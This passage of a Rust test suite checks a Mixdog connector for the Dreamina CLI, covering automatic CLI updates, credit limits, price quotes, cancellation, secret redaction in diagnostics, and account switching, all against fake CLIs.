    dreamina.set(&json!({ "update": true })).await.unwrap();
    let command = |(terminal, command): (&str, &str)| vec![(terminal.to_owned(), command.to_owned())];
    assert_eq!(*cli.installed.lock().unwrap(), command(UPDATE_COMMANDS[0]), "the global edition updates from its own installer");
    // Click-time update does not fetch `version` again before running install (only status() after install calls version).
    let version_calls_during_set = cli.calls()[calls_before..].iter().filter(|call| call.first().map(String::as_str) == Some("version")).count();
    assert_eq!(version_calls_during_set, 1, "only post-update status() reads version");
    let current = stationary(FakeCli::new(6), dir.path(), mixdog_rt::testing::tokens().durability_io);
    assert_eq!(current.status().await["update"], Value::Null);
    assert_eq!(current.set(&json!({ "update": true })).await.unwrap_err(), "Dreamina has no update for this system.");

    // Jimeng's edition updates from Jimeng's installer; a CLI that names no edition gets no installer run.
    let jimeng = Arc::new(FakeCli::with(6, true, Some(update.clone())));
    *jimeng.distribution.lock().unwrap() = json!("cn");
    let dreamina = stationary(jimeng.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.status().await;
    dreamina.set(&json!({ "update": true })).await.unwrap();
    assert_eq!(*jimeng.installed.lock().unwrap(), command(UPDATE_COMMANDS[1]));
    let unnamed = Arc::new(FakeCli::with(6, true, Some(update)));
    *unnamed.distribution.lock().unwrap() = Value::Null;
    let dreamina = stationary(unnamed.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    assert_eq!(dreamina.status().await["update"]["installable"], false);
    assert_eq!(dreamina.set(&json!({ "update": true })).await.unwrap_err(), "Dreamina has no update for this system.");
    assert!(unnamed.installed.lock().unwrap().is_empty());
}

/// A CLI of a version the test sets, which its installer brings to the lowest version Mixdog keeps unless the test makes
/// it fail or deliver nothing.
struct AgingCli {
    cli: Arc<FakeCli>,
    present: bool,
    /// What `version` reports; none answers as a CLI whose version cannot be read.
    version: Mutex<Option<String>>,
    /// The edition `version` reports.
    distribution: Mutex<&'static str>,
    /// Why the installer fails.
    failure: Mutex<Option<String>>,
    /// Whether an installer that succeeds leaves the new version; unset, it exits 0 having installed nothing.
    delivers: AtomicBool,
    /// Every installer run, failed or not.
    attempts: Mutex<Vec<(String, String)>>,
    /// While set, `schema` answers only as the test lets it, one permit per call.
    hold_schema: AtomicBool,
    schemas: tokio::sync::Semaphore,
}

impl AgingCli {
    fn new(version: Option<&str>, present: bool) -> Arc<Self> {
        Arc::new(Self {
            cli: FakeCli::new(6),
            present,
            version: Mutex::new(version.map(str::to_owned)),
            distribution: Mutex::new("global"),
            failure: Mutex::default(),
            delivers: AtomicBool::new(true),
            attempts: Mutex::default(),
            hold_schema: AtomicBool::new(false),
            schemas: tokio::sync::Semaphore::new(0),
        })
    }

    fn attempts(&self) -> Vec<(String, String)> {
        self.attempts.lock().unwrap().clone()
    }
}

#[async_trait]
impl DreaminaCli for AgingCli {
    async fn installed(&self) -> bool {
        self.present
    }

    async fn install(&self, terminal: &str, command: &str) -> Result<(), String> {
        self.attempts.lock().unwrap().push((terminal.to_owned(), command.to_owned()));
        let failure = self.failure.lock().unwrap().clone();
        if let Some(failure) = failure {
            return Err(failure);
        }
        if self.delivers.load(Ordering::SeqCst) {
            *self.version.lock().unwrap() = Some(LOWEST_CLI_VERSION.to_owned());
        }
        Ok(())
    }

    async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
        if args.first().map(String::as_str) == Some("version") {
            let version = self.version.lock().unwrap().clone();
            let distribution = *self.distribution.lock().unwrap();
            return match version {
                Some(version) => ok(json!({ "version": version, "distribution": distribution })),
                None => CliReply { exit: 1, timed_out: false, body: Value::Null, output: "unknown command \"version\"".to_owned() },
            };
        }
        if args == ["schema"] && self.hold_schema.load(Ordering::SeqCst) {
            self.schemas.acquire().await.unwrap().forget();
        }
        self.cli.run(args, timeout, cancel).await
    }
}

/// A Dreamina whose CLI stays as the test leaves it: it never updates an old one on its own. It asks about a run as soon
/// as it is submitted, as most tests have theirs finished by then.
fn stationary(cli: Arc<dyn DreaminaCli>, data_dir: &Path, io: mixdog_rt::DurabilityIo) -> Arc<Dreamina> {
    let dreamina = Dreamina::starting(cli, data_dir, io, false);
    dreamina.set_asks_at_once(true);
    dreamina
}

/// A folder Dreamina was connected in by an earlier run of the core.
async fn connected_before() -> tempfile::TempDir {
    let dir = tempfile::tempdir().unwrap();
    stationary(FakeCli::new(6), dir.path(), mixdog_rt::testing::tokens().durability_io).set(&json!({ "connected": true })).await.unwrap();
    dir
}

/// A folder Dreamina was connected in, with a charged run still journaled (`job-stuck`) that keeps an update waiting.
async fn connected_with_open_run() -> tempfile::TempDir {
    let dir = connected_before().await;
    let stuck = json!({ "kind": "rework", "submitId": "submit-stuck", "projectId": "project-1", "nodeId": "node_source",
        "outputNodeId": "node_stuck", "canvasUrl": "https://dreamina.example/canvas" });
    super::dreamina::mutate_submissions(&dir.path().join("media"), |map| {
        map.insert("job-stuck".into(), stuck);
        true
    })
    .unwrap();
    dir
}

async fn stop_open_run(dreamina: &Arc<Dreamina>) {
    dreamina.set(&json!({ "stopRecovery": { "job": "job-stuck", "confirmed": true } })).await.unwrap();
}

/// The core started on `cli` in `dir`, bringing an old CLI up to date.
fn started(cli: &Arc<AgingCli>, dir: &tempfile::TempDir) -> Arc<Dreamina> {
    Dreamina::starting(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io, true)
}

/// Once the update has found the CLI in use and waits for it.
async fn update_waiting(dreamina: &Dreamina) {
    dreamina.auto_update().wait_for(|phase| *phase == AutoUpdate::Waiting).await.unwrap();
}

/// How the core's own update of an old CLI ended.
async fn update_outcome(dreamina: &Dreamina) -> AutoUpdate {
    let mut phase = dreamina.auto_update();
    phase.wait_for(|phase| !matches!(phase, AutoUpdate::Pending | AutoUpdate::Waiting)).await.unwrap().clone()
}

fn installer(edition: usize) -> (String, String) {
    (UPDATE_COMMANDS[edition].0.to_owned(), UPDATE_COMMANDS[edition].1.to_owned())
}

fn global_installer() -> (String, String) {
    installer(0)
}

/// A connected CLI older than the lowest version Mixdog keeps is updated with its edition's installer once, when the
/// core starts; status then reports the new version and offers no update.
#[tokio::test]
async fn an_old_connected_cli_is_updated_once_when_the_core_starts() {
    let dir = connected_before().await;
    let cli = AgingCli::new(Some("1.4.0"), true);
    let dreamina = started(&cli, &dir);
    assert_eq!(update_outcome(&dreamina).await, AutoUpdate::Installed);
    assert_eq!(cli.attempts(), vec![global_installer()]);
    let status = dreamina.status().await;
    assert_eq!(status["version"], LOWEST_CLI_VERSION, "{status}");
    assert_eq!(status["update"], Value::Null, "{status}");
    assert_eq!(status["connected"], true, "{status}");
    dreamina.models().await.unwrap();
    dreamina.status().await;
    assert_eq!(cli.attempts().len(), 1, "once per start");
}

/// The update waits while a charged run is still journaled, installs at the first moment none is, and the model list is
/// read again after it.
#[tokio::test]
async fn the_cli_update_waits_for_a_journaled_charged_run_and_rereads_the_models_after() {
    let dir = connected_with_open_run().await;
    let cli = AgingCli::new(Some("1.4.0"), true);
    let dreamina = started(&cli, &dir);
    update_waiting(&dreamina).await;
    let lists = || cli.cli.steps().iter().filter(|step| *step == "model list").count();
    dreamina.models().await.unwrap();
    let listed = lists();
    dreamina.status().await;
    assert!(cli.attempts().is_empty(), "nothing is installed while a charged run is journaled");

    stop_open_run(&dreamina).await;
    assert_eq!(update_outcome(&dreamina).await, AutoUpdate::Installed);
    assert_eq!(cli.attempts(), vec![global_installer()]);
    dreamina.models().await.unwrap();
    assert!(lists() > listed, "the model list is read again after the update");
    assert_eq!(dreamina.status().await["version"], LOWEST_CLI_VERSION);
}

/// A charged run taken off the journal outside any Dreamina call, as start-up cleanup does for a job already saved,
/// wakes the waiting update.
#[tokio::test]
async fn the_cli_update_wakes_when_the_journal_is_emptied_outside_dreamina() {
    let dir = connected_with_open_run().await;
    let cli = AgingCli::new(Some("1.4.0"), true);
    let dreamina = started(&cli, &dir);
    update_waiting(&dreamina).await;
    super::dreamina::mutate_submissions(&dir.path().join("media"), |map| map.shift_remove("job-stuck").is_some()).unwrap();
    let outcome = mixdog_rt::time::timeout(Duration::from_secs(30), update_outcome(&dreamina)).await.expect("the emptied journal wakes the update");
    assert_eq!(outcome, AutoUpdate::Installed);
    assert_eq!(cli.attempts(), vec![global_installer()]);
}

/// What the update decided before its wait is decided again when it installs: a Dreamina disconnected meanwhile is left
/// alone, and a CLI replaced by another edition gets that edition's installer.
#[tokio::test]
async fn what_the_cli_update_decided_before_its_wait_is_decided_again_when_it_installs() {
    let dir = connected_with_open_run().await;
    let cli = AgingCli::new(Some("1.4.0"), true);
    let dreamina = started(&cli, &dir);
    update_waiting(&dreamina).await;
    dreamina.set(&json!({ "connected": false })).await.unwrap();
    stop_open_run(&dreamina).await;
    assert_eq!(update_outcome(&dreamina).await, AutoUpdate::LeftAlone);
    assert!(cli.attempts().is_empty(), "disconnected while it waited");

    let dir = connected_with_open_run().await;
    let cli = AgingCli::new(Some("1.4.0"), true);
    let dreamina = started(&cli, &dir);
    update_waiting(&dreamina).await;
    *cli.distribution.lock().unwrap() = "cn";
    stop_open_run(&dreamina).await;
    assert_eq!(update_outcome(&dreamina).await, AutoUpdate::Installed);
    assert_eq!(cli.attempts(), vec![installer(1)], "Jimeng's edition updates from its own installer");
}

/// An installer that exits 0 having delivered nothing is a failed update: the connector offers it with why, and it is
/// not tried again.
#[tokio::test]
async fn an_installer_that_leaves_the_cli_old_is_a_failed_update() {
    let dir = connected_before().await;
    let cli = AgingCli::new(Some("1.4.0"), true);
    cli.delivers.store(false, Ordering::SeqCst);
    let dreamina = started(&cli, &dir);
    let outcome = update_outcome(&dreamina).await;
    assert!(matches!(&outcome, AutoUpdate::Failed(error, _) if error.contains("1.4.0")), "{outcome:?}");
    let status = dreamina.status().await;
    assert_eq!(status["version"], "1.4.0", "{status}");
    assert_eq!(status["update"]["version"], LOWEST_CLI_VERSION, "{status}");
    assert_eq!(status["update"]["installable"], true, "{status}");
    assert!(status["update"]["summary"].as_str().is_some_and(|summary| summary.contains("still reports version 1.4.0")), "{status}");
    dreamina.status().await;
    assert_eq!(cli.attempts().len(), 1, "not tried again");
}

/// After a failed automatic install, a CLI that no longer names its edition is still offered the installer that install
/// chose, and the Update button runs it.
#[tokio::test]
async fn a_failed_cli_update_stays_installable_when_the_cli_no_longer_names_its_edition() {
    let dir = connected_before().await;
    let cli = AgingCli::new(Some("1.4.0"), true);
    *cli.distribution.lock().unwrap() = "cn";
    cli.delivers.store(false, Ordering::SeqCst);
    let dreamina = started(&cli, &dir);
    assert!(matches!(update_outcome(&dreamina).await, AutoUpdate::Failed(..)));
    *cli.version.lock().unwrap() = None;
    let status = dreamina.status().await;
    assert_eq!(status["update"]["version"], LOWEST_CLI_VERSION, "{status}");
    assert_eq!(status["update"]["installable"], true, "{status}");

    cli.delivers.store(true, Ordering::SeqCst);
    let updated = dreamina.set(&json!({ "update": true })).await.unwrap();
    assert_eq!(cli.attempts(), vec![installer(1), installer(1)], "Jimeng's installer, as the failed install chose");
    assert_eq!(updated["update"], Value::Null, "{updated}");
}

/// A catalog read begun before the CLI is updated does not leave what the CLI it began on said as the known contract.
#[tokio::test]
async fn a_catalog_read_begun_before_a_cli_update_is_not_kept_after_it() {
    let dir = connected_before().await;
    let cli = AgingCli::new(Some("1.4.0"), true);
    *cli.failure.lock().unwrap() = Some("offline".to_owned());
    let dreamina = started(&cli, &dir);
    assert!(matches!(update_outcome(&dreamina).await, AutoUpdate::Failed(..)));
    assert_eq!(dreamina.status().await["update"]["installable"], true);
    *cli.failure.lock().unwrap() = None;

    cli.hold_schema.store(true, Ordering::SeqCst);
    let read = dreamina.refresh_models();
    futures::pin_mut!(read);
    assert!(futures::poll!(&mut read).is_pending(), "the read waits on the CLI's schema");
    dreamina.set(&json!({ "update": true })).await.unwrap();
    cli.schemas.add_permits(1);
    read.await.unwrap();
    assert!(!dreamina.knows_contract(), "a read begun before the update is not kept after it");
    cli.hold_schema.store(false, Ordering::SeqCst);
    dreamina.refresh_models().await.unwrap();
    assert!(dreamina.knows_contract(), "a read begun after the update is kept");
}

/// A Dreamina that is not connected, has no CLI, or whose CLI's version cannot be read is left alone.
#[tokio::test]
async fn the_cli_update_leaves_alone_a_user_not_connected_without_a_cli_or_with_an_unreadable_version() {
    let not_connected = tempfile::tempdir().unwrap();
    let old = AgingCli::new(Some("1.4.0"), true);
    assert_eq!(update_outcome(&started(&old, &not_connected)).await, AutoUpdate::LeftAlone);
    assert!(old.attempts().is_empty(), "not connected");

    let dir = connected_before().await;
    let missing = AgingCli::new(Some("1.4.0"), false);
    assert_eq!(update_outcome(&started(&missing, &dir)).await, AutoUpdate::LeftAlone);
    assert!(missing.attempts().is_empty(), "no CLI");

    let unreadable = AgingCli::new(None, true);
    let dreamina = started(&unreadable, &dir);
    assert_eq!(update_outcome(&dreamina).await, AutoUpdate::LeftAlone);
    assert!(unreadable.attempts().is_empty(), "a version that cannot be read");
    assert_eq!(dreamina.status().await["update"], Value::Null);

    let current = AgingCli::new(Some(LOWEST_CLI_VERSION), true);
    assert_eq!(update_outcome(&started(&current, &dir)).await, AutoUpdate::LeftAlone);
    assert!(current.attempts().is_empty(), "a CLI that is not old");
}

/// A failed automatic update is not tried again: the old CLI keeps working, and the connector offers the update with
/// why it failed, for its Update button to install.
#[tokio::test]
async fn a_failed_cli_update_is_offered_on_the_connector_and_not_tried_again() {
    let dir = connected_before().await;
    let cli = AgingCli::new(Some("1.4.0"), true);
    *cli.failure.lock().unwrap() = Some("The Dreamina CLI installer did not finish (exit 1): dreamina-canvas.exe is in use.".to_owned());
    let dreamina = started(&cli, &dir);
    let outcome = update_outcome(&dreamina).await;
    assert!(matches!(&outcome, AutoUpdate::Failed(error, _) if error.contains("is in use")), "{outcome:?}");

    let status = dreamina.status().await;
    assert_eq!(status["version"], "1.4.0", "{status}");
    assert_eq!(status["connected"], true, "{status}");
    assert_eq!(status["update"]["version"], LOWEST_CLI_VERSION, "{status}");
    assert_eq!(status["update"]["installable"], true, "{status}");
    assert!(status["update"]["summary"].as_str().is_some_and(|summary| summary.contains("is in use")), "{status}");
    dreamina.models().await.unwrap();
    dreamina.status().await;
    assert_eq!(cli.attempts().len(), 1, "not tried again");

    *cli.failure.lock().unwrap() = None;
    let updated = dreamina.set(&json!({ "update": true })).await.unwrap();
    assert_eq!(cli.attempts(), vec![global_installer(), global_installer()]);
    assert_eq!(updated["version"], LOWEST_CLI_VERSION, "{updated}");
    assert_eq!(updated["update"], Value::Null, "{updated}");
}

/// A price above the user's limit runs nothing, spends nothing and leaves no node behind.
#[tokio::test]
async fn a_price_above_the_limit_is_refused_before_anything_runs() {
    let (_dir, cli, dreamina) = connected(150).await;
    let failure = generate_image(&dreamina, json!({ "aspectRatio": "16:9", "resolution": "2K" })).await.unwrap_err();
    assert_eq!(failure.code.as_deref(), Some("MEDIA_CREDIT_LIMIT"));
    assert!(failure.message.contains("150") && failure.message.contains("100"), "{}", failure.message);
    let steps = cli.steps();
    assert!(!steps.iter().any(|step| step == "node confirm" || step == "node run"), "{steps:?}");
    assert!(steps.contains(&"node delete".to_owned()));
}

/// A price is the quote of a node saved without running; the same kind of generation is answered from it
/// without asking the CLI again, other options are priced on their own.
#[tokio::test]
async fn a_price_is_quoted_without_running_and_kept_for_its_kind_of_generation() {
    let (_dir, cli, dreamina) = connected(6).await;
    let options = json!({ "aspectRatio": "16:9", "resolution": "2K" });
    let image = ("image", "seedream_4.5", "");
    // The node a price was quoted on comes off the canvas on its own time; only quotes count here.
    let quotes = || cli.steps().iter().filter(|step| *step == "node quote").count();
    assert_eq!(dreamina.price(image, &options, Vec::new(), &[]).await.unwrap(), 6);
    let steps = cli.steps();
    assert!(!steps.iter().any(|step| step == "node confirm" || step == "node run"), "{steps:?}");
    assert_eq!(quotes(), 1);
    assert_eq!(dreamina.price(("image", "seedream_4.5", "other words"), &options, Vec::new(), &[]).await.unwrap(), 6);
    assert_eq!(quotes(), 1, "a known price asks nothing, whatever the words");
    dreamina.price(image, &json!({ "aspectRatio": "16:9", "resolution": "4K" }), Vec::new(), &[]).await.unwrap();
    assert_eq!(quotes(), 2, "other options are priced on their own");
    let speech = ("audio", "seed_audio_v1", "Hello");
    dreamina.price(speech, &json!({ "voice": "1921" }), Vec::new(), &[]).await.unwrap();
    assert_eq!(value_of(&cli.last_of("node create"), "--prompt"), "Hello", "speech is priced by the words it reads");
    dreamina.price(("audio", "seed_audio_v1", "Hello again"), &json!({ "voice": "1921" }), Vec::new(), &[]).await.unwrap();
    assert_eq!(quotes(), 4, "other words are priced on their own");
}

/// The price is named as soon as Dreamina quotes it: taking the quoted node off the canvas does not hold it back.
#[tokio::test]
async fn a_price_is_named_before_its_node_is_taken_off() {
    let (_dir, cli, dreamina) = connected(6).await;
    cli.deletions.send_replace(false);
    let mut deleted = cli.deleted.subscribe();
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    let price = dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]);
    let price = tokio::time::timeout(Duration::from_secs(10), price).await.expect("the price waits for no deletion");
    assert_eq!(price.unwrap(), 6);
    let node = value_of(&cli.call_of("node create"), "--node-id").to_owned();
    cli.deletions.send_replace(true);
    let taken_off = tokio::time::timeout(Duration::from_secs(10), deleted.wait_for(|nodes| nodes.contains(&node))).await;
    assert!(taken_off.expect("the quoted node is taken off").is_ok());
}

/// Getting a preview price uploads no attached file; files leave the machine only on Generate, where
/// a reference is uploaded once on its canvas and re-uploaded only after a refused save.
#[tokio::test]
async fn a_reference_is_uploaded_once_for_every_price_and_generation_on_its_canvas() {
    let (_dir, cli, dreamina) = connected(6).await;
    let uploads = || cli.steps().iter().filter(|step| *step == "resource upload").count();
    let (image, picture) = (("image", "seedream_4.5", ""), finished_image().await);
    let deferred = dreamina.price(image, &json!({ "aspectRatio": "16:9", "resolution": "2K" }), vec![picture.clone()], &[]).await.unwrap_err();
    assert_eq!(deferred.code.as_deref(), Some(MEDIA_PRICE_DEFERRED));
    assert_eq!(uploads(), 0, "preview price must not upload attached files");
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    generate(&dreamina, ("image", "seedream_4.5"), options.clone(), vec![picture.clone()], &[]).await.unwrap();
    assert_eq!(uploads(), 1);
    assert!(cli.last_of("node create").contains(&"--ref=res:upload-1".to_owned()));
    // Once a generation cached the price for this reference count, a later preview price answers without uploading.
    assert_eq!(dreamina.price(image, &options, vec![picture.clone()], &[]).await.unwrap(), 6);
    assert_eq!(uploads(), 1);

    cli.refuse_saves.store(true, Ordering::SeqCst);
    generate(&dreamina, ("image", "seedream_4.5"), options.clone(), vec![picture.clone()], &[]).await.unwrap_err();
    cli.refuse_saves.store(false, Ordering::SeqCst);
    generate(&dreamina, ("image", "seedream_4.5"), options, vec![picture], &[]).await.unwrap();
    assert_eq!(uploads(), 2, "a refused save uploads its references again");
}

/// The quote a generation was approved at is the price shown for the next one of its kind.
#[tokio::test]
async fn a_generations_quote_is_the_next_price_of_its_kind() {
    let (_dir, cli, dreamina) = connected(6).await;
    let options = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    generate_image(&dreamina, options.clone()).await.unwrap();
    let asked = cli.calls().len();
    assert_eq!(dreamina.price(("image", "seedream_4.5", ""), &options, Vec::new(), &[]).await.unwrap(), 6);
    assert_eq!(cli.calls().len(), asked);
}

/// A value the model does not offer is refused before the canvas is touched.
#[tokio::test]
async fn an_option_the_model_does_not_offer_is_refused_before_saving() {
    let (_dir, cli, dreamina) = connected(6).await;
    let failure = generate_image(&dreamina, json!({ "aspectRatio": "auto", "resolution": "2K" })).await.unwrap_err();
    assert_eq!(failure.code.as_deref(), Some("MEDIA_OPTION_UNSUPPORTED"));
    assert!(!cli.steps().iter().any(|step| step.starts_with("node") || step.starts_with("canvas")));
}

/// Connecting a signed-in CLI is kept across restarts, and the limit the user sets is kept with it.
#[tokio::test]
async fn the_connection_and_its_limit_survive_a_restart() {
    let (dir, _cli, dreamina) = connected(6).await;
    dreamina.set(&json!({ "creditLimit": 250 })).await.unwrap();
    let again = stationary(FakeCli::new(6), dir.path(), mixdog_rt::testing::tokens().durability_io);
    assert!(again.connected().await);
    let status = again.status().await;
    assert_eq!((status["creditLimit"].as_i64(), status["account"]["credits"].as_str()), (Some(250), Some("59026")));
    again.set(&json!({ "connected": false })).await.unwrap();
    assert!(!again.connected().await);
}

/// Signing out clears the CLI's sign-in and ends the connection; signing out while connecting
/// starts another account's sign-in, and the old account no longer generates meanwhile.
#[tokio::test]
async fn signing_out_ends_the_connection_and_switching_starts_another_sign_in() {
    let (_dir, cli, dreamina) = connected(6).await;
    let status = dreamina.set(&json!({ "signOut": true })).await.unwrap();
    assert_eq!((status["connected"].as_bool(), status["signedIn"].as_bool()), (Some(false), Some(false)));
    assert!(cli.steps().contains(&"auth logout".to_owned()), "{:?}", cli.steps());

    let (_dir, cli, dreamina) = connected(6).await;
    let status = dreamina.set(&json!({ "signOut": true, "connected": true })).await.unwrap();
    assert_eq!(status["connected"], false);
    assert_eq!(status["signIn"]["code"], "ABCD-1234");
    let steps = cli.steps();
    let at = |step: &str| steps.iter().position(|seen| seen == step).unwrap_or(usize::MAX);
    assert!(at("auth logout") < at("auth login"), "{steps:?}");
}

#[tokio::test]
async fn disconnected_dreamina_makes_no_cli_calls_for_models_or_refresh() {
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(6);
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    let err = dreamina.models().await.unwrap_err();
    assert_eq!(err.message.as_deref(), Some("Dreamina is not connected. Connect it in Extensions → Connectors."));
    assert!(dreamina.refresh_models().await.is_err());
    assert!(cli.calls().is_empty(), "expected zero CLI calls while disconnected, got {:?}", cli.calls());
}

#[tokio::test]
async fn multi_image_transparent_cutouts_cannot_exceed_the_per_run_credit_limit() {
    let (_dir, cli, dreamina) = connected(6).await;
    // Limit = 14: base generation costs 6 -> 8 remains. Two pictures need 6 each (12 total): first cutout
    // gets --credit-ceiling=8 and spends 6, leaving 2 -> second cutout gets --credit-ceiling=2.
    dreamina.set(&json!({ "creditLimit": 14 })).await.unwrap();
    let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "count": 2, "background": "transparent" })).await.unwrap();
    assert_eq!(media.outputs.len(), 2);
    let ceilings: Vec<String> = cli
        .calls()
        .into_iter()
        .filter(|call| call.starts_with(&["node".to_owned(), "cutout".to_owned()]))
        .map(|call| value_of(&call, "--credit-ceiling").to_owned())
        .collect();
    assert_eq!(ceilings, ["8", "2"]);

    // Limit = 12: the first cutout spends the 6 left, so the second picture stays as made instead of failing the paid run.
    dreamina.set(&json!({ "creditLimit": 12 })).await.unwrap();
    let before = cli.calls().len();
    let media = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "count": 2, "background": "transparent" })).await.unwrap();
    assert_eq!((media.outputs.len(), media.credits), (2, Some(12)));
    let cutouts = cli.calls()[before..].iter().filter(|call| call.starts_with(&["node".to_owned(), "cutout".to_owned()])).count();
    assert_eq!(cutouts, 1);

    // Limit = 6 with 6-credit base leaves 0 for cutout: refused before node confirm so nothing is spent.
    dreamina.set(&json!({ "creditLimit": 6 })).await.unwrap();
    let before = cli.calls().len();
    let err = generate_image(&dreamina, json!({ "aspectRatio": "1:1", "background": "transparent" })).await.unwrap_err();
    assert_eq!(err.code.as_deref(), Some("MEDIA_CREDIT_LIMIT"));
    let after: Vec<String> = cli.calls()[before..].iter().map(|c| c.iter().take(2).cloned().collect::<Vec<_>>().join(" ")).collect();
    assert!(!after.iter().any(|s| s == "node confirm" || s == "node run"), "{after:?}");
}

#[tokio::test]
async fn cancel_during_confirm_stops_before_run_and_cancel_after_run_reports_already_submitted() {
    struct CancelOnStep {
        cli: Arc<FakeCli>,
        cancel_at: &'static str,
        cancel: CancellationToken,
    }
    #[async_trait]
    impl DreaminaCli for CancelOnStep {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.cli.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let step = args.iter().take(2).cloned().collect::<Vec<_>>().join(" ");
            let reply = self.cli.run(args, timeout, cancel).await;
            if step == self.cancel_at {
                self.cancel.cancel();
            }
            reply
        }
    }

    // Case 1: cancel arrives during `node confirm` -> stops before `node run`, discards node, returns MEDIA_CANCELED.
    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let cancel = CancellationToken::new();
    let cli = Arc::new(CancelOnStep { cli: inner.clone(), cancel_at: "node confirm", cancel: cancel.clone() });
    let dreamina = stationary(cli, dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let err = dreamina
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "a cat",
            options: &json!({ "aspectRatio": "1:1", "resolution": "2K" }),
            references: Vec::new(),
            clips: Vec::new(),
            cancel: &cancel,
            progress: &|_| {},
        })
        .await
        .unwrap_err();
    assert_eq!(err.code.as_deref(), Some("MEDIA_CANCELED"));
    assert!(!inner.steps().contains(&"node run".to_owned()), "node run must not execute after cancel in confirm");
    assert!(inner.steps().contains(&"node delete".to_owned()), "unrun node is discarded");

    // Case 2: cancel arrives during `operation wait` after `node run` -> returns MEDIA_ALREADY_SUBMITTED and keeps node.
    let dir2 = tempfile::tempdir().unwrap();
    let inner2 = FakeCli::new(6);
    let cancel2 = CancellationToken::new();
    let cli2 = Arc::new(CancelOnStep { cli: inner2.clone(), cancel_at: "operation wait", cancel: cancel2.clone() });
    let dreamina2 = stationary(cli2, dir2.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina2.set(&json!({ "connected": true })).await.unwrap();
    let err2 = dreamina2
        .generate(DreaminaRequest {
            kind: "image",
            model: "seedream_4.5",
            prompt: "a dog",
            options: &json!({ "aspectRatio": "1:1", "resolution": "2K" }),
            references: Vec::new(),
            clips: Vec::new(),
            cancel: &cancel2,
            progress: &|_| {},
        })
        .await
        .unwrap_err();
    assert_eq!(err2.code.as_deref(), Some(MEDIA_ALREADY_SUBMITTED));
    assert!(inner2.steps().contains(&"node run".to_owned()));
    assert!(!inner2.steps().contains(&"node delete".to_owned()), "submitted node stays on canvas");
}

#[test]
fn cli_output_and_diagnostics_redact_tokens_codes_and_session_urls() {
    let reply = CliReply {
        exit: 1,
        timed_out: false,
        body: json!({
            "ok": false,
            "error": {
                "message": "auth failed at https://dreamina.example/auth/device?user_code=ABCD-9999&token=secretTok123",
                "diagnostics": [
                    { "detail": "{\"creditConfirmationToken\":\"tok_live_999\",\"deviceCode\":\"dev_xyz\"} --credit-token=ctok_777 Authorization: Bearer eyJhbGciOi.aaa.bbb" },
                    { "detail": "Cookie: sid=cookie_secret_1; theme=dark" }
                ]
            }
        }),
        output: String::new(),
    };
    let text = reply.error_text();
    for secret in ["ABCD-9999", "secretTok123", "tok_live_999", "dev_xyz", "ctok_777", "eyJhbGciOi.aaa.bbb", "cookie_secret_1"] {
        assert!(!text.contains(secret), "secret {secret} leaked in: {text}");
    }
    assert!(text.contains("[REDACTED]"), "{text}");
}

#[tokio::test]
async fn failed_credit_limit_save_leaves_active_limit_unchanged() {
    let dir = tempfile::tempdir().unwrap();
    let cli = FakeCli::new(6);
    let dreamina = stationary(cli, dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true, "creditLimit": 120 })).await.unwrap();
    // Subsequent saves fail on disk: over a directory, on Windows over a read-only file (over a directory it retries for seconds).
    let state_file = dir.path().join("media").join("dreamina.json");
    if cfg!(windows) {
        mixdog_testkit::set_readonly(&state_file, true);
    } else {
        std::fs::remove_file(&state_file).unwrap();
        std::fs::create_dir(&state_file).unwrap();
    }
    assert!(dreamina.set(&json!({ "creditLimit": 500 })).await.is_err());
    assert_eq!(dreamina.status().await["creditLimit"].as_i64(), Some(120), "active limit must stay 120 after failed save");
}

#[tokio::test]
async fn disconnect_and_account_switch_clear_canvas_prices_and_drafts() {
    struct SwitchingCli {
        inner: Arc<FakeCli>,
        account_name: Mutex<String>,
        canvas_seq: Mutex<usize>,
    }
    #[async_trait]
    impl DreaminaCli for SwitchingCli {
        async fn installed(&self) -> bool {
            true
        }
        async fn install(&self, t: &str, c: &str) -> Result<(), String> {
            self.inner.install(t, c).await
        }
        async fn run(&self, args: Vec<String>, timeout: Duration, cancel: Option<CancellationToken>) -> CliReply {
            let words: Vec<&str> = args.iter().map(String::as_str).collect();
            match words.as_slice() {
                ["auth", "account", ..] => {
                    self.inner.calls.lock().unwrap().push(args.clone());
                    let name = self.account_name.lock().unwrap().clone();
                    ok(json!({ "displayName": name, "availableCredits": "100", "isVip": true }))
                }
                ["canvas", "create", ..] => {
                    self.inner.calls.lock().unwrap().push(args.clone());
                    let mut seq = self.canvas_seq.lock().unwrap();
                    *seq += 1;
                    ok(json!({ "project": { "projectId": format!("project-{}", *seq) } }))
                }
                _ => self.inner.run(args, timeout, cancel).await,
            }
        }
    }

    let dir = tempfile::tempdir().unwrap();
    let inner = FakeCli::new(6);
    let cli = Arc::new(SwitchingCli { inner: inner.clone(), account_name: Mutex::new("alice".into()), canvas_seq: Mutex::new(0) });
    let dreamina = stationary(cli.clone(), dir.path(), mixdog_rt::testing::tokens().durability_io);
    dreamina.set(&json!({ "connected": true })).await.unwrap();
    let opts = json!({ "aspectRatio": "1:1", "resolution": "2K" });
    dreamina.price(("image", "seedream_4.5", ""), &opts, Vec::new(), &[]).await.unwrap();
    assert_eq!(value_of(&inner.last_of("node create"), "--project-id"), "project-1");

    // An account switched outside Mixdog is shown, never adopted: it is charged nothing until it is connected here,
